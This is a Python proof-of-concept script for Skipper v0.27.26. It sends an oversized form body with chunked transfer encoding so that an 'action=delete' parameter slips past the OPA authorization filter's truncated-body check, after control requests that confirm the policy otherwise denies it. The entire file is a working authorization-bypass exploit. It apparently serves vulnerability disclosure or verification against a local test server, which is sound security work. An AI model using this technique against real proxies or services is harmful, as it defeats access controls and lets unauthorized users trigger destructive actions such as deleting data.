#!/usr/bin/env python3
"""Skipper v0.27.26 opaAuthorizeRequestWithBody: chunked bodies bypass the truncated_body check.
Usage: python3 -I proof.py http://127.0.0.1:9090"""
import sys, http.client, urllib.parse

base = urllib.parse.urlsplit(sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:9090')
FORM = 'application/x-www-form-urlencoded'

def send(body, chunked, ctype=FORM):
    c = http.client.HTTPConnection(base.hostname, base.port or 80, timeout=15)
    c.putrequest('POST', '/orders')
    c.putheader('Content-Type', ctype)
    if chunked:
        c.putheader('Transfer-Encoding', 'chunked'); c.endheaders()
        c.send(b'%x\r\n%s\r\n0\r\n\r\n' % (len(body), body))
    else:
        c.putheader('Content-Length', str(len(body))); c.endheaders(); c.send(body)
    r = c.getresponse(); data = r.read(); c.close()
    print('  chunked=%s len=%d -> %d %r' % (chunked, len(body), r.status, data[:160]))
    return r.status, data

ok = True
try:
    print('[control 1] anonymous normal order is allowed')
    s, d = send(b'action=place', False); ok &= (s == 200 and b'order stored' in d)
    print('[control 2] action=delete is denied (Content-Length and chunked)')
    s, d = send(b'action=delete', False); ok &= (s == 403)
    s, d = send(b'action=delete', True); ok &= (s == 403)
    # 'delete' placed beyond the 64-byte OPA body cap
    payload = b'action=place&pad=' + b'A' * 80 + b'&action=delete'
    print('[control 3] oversized body with Content-Length is denied (truncated_body=true)')
    s, d = send(payload, False); ok &= (s == 403)
    if not ok:
        print('controls failed; setup not as expected'); sys.exit(1)
    print('[gap] same oversized body sent with Transfer-Encoding: chunked')
    s, d = send(payload, True)
except Exception as e:
    print('error:', e); sys.exit(1)
if s == 200 and b'all orders deleted' in d:
    print('action=delete reached the application through the proxy')
    print('PROOF: OK'); sys.exit(0)
print('gap not shown'); sys.exit(1)
